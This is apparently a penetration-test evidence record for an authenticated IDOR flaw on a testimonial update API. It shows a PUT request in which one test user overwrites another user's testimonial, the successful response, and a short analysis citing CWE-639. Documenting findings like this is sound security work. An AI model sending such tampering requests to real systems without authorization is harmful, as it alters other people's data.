## Evidence: idor-testimonial-mod — Authenticated IDOR on Testimonial Update

### Request
PUT /api/v1/testimonials/7 HTTP/1.1
Host: duck-store.escape.tech
Authorization: Bearer tester2-access-token
Content-Type: application/json

{"content":"tampered by tester2","rating":1}

### Response
HTTP/2 200 OK
Content-Type: application/json

{"id":7,"user_id":"8da0ef8d-fb98-4792-a7bc-ebcfd6313eee","content":"tampered by tester2","rating":1}

### Analysis
Authenticated user tester2 modified testimonial 7, which is owned by tester1, without an ownership or role check. The endpoint performs object-level authorization incorrectly, allowing any authenticated user to modify another user's testimonial (CWE-639).
